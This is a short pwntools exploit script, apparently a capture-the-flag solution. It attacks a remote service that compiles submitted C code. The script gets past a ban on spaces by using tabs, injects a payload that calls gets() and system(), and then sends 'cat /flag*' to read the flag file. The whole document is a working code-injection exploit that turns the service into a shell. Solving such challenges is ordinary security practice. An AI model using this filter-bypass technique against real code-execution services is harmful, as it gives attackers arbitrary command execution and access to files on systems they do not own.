from pwn import *

import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 50001

r = remote(HOST, PORT)

# Payload: declare struct buffer (tabs as whitespace since spaces are banned),
# gets() reads command from stdin, system() executes it
payload = b'struct{char\ta;char\tb;char\tc;char\td;char\te;char\tf;char\tg;char\th;char\ti;char\tj;char\tk;char\tl;char\tm;char\tn;char\to;char\tp;char\tq;char\tr;char\ts;char\tt;char\tu;char\tv;char\tw;char\tx;char\ty;char\tz;}s;gets(&s);system(&s);'

r.recvuntil(b"> ")
r.sendline(payload)

# Wait for "Good luck!" which means compilation succeeded
resp = r.recvuntil(b"Good luck!", timeout=10)
log.info(resp.decode())

# Now the compiled binary is running and waiting for gets() input
# Send command to cat the flag
r.sendline(b"cat /flag*")

flag = r.recvall(timeout=5)
print(flag.decode())
